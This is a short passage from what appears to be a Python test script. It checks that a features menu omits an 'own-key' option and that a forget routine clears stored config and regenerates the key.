ok("not in the menu", "own-key" not in json.dumps(g.FEATURES)); g.forget(); ok("Forget all: own keys too", g.cfg == {} and g.key() != made and "PRIVATE" in g.cfg["key"] != own)
sys.exit(bool(bad))
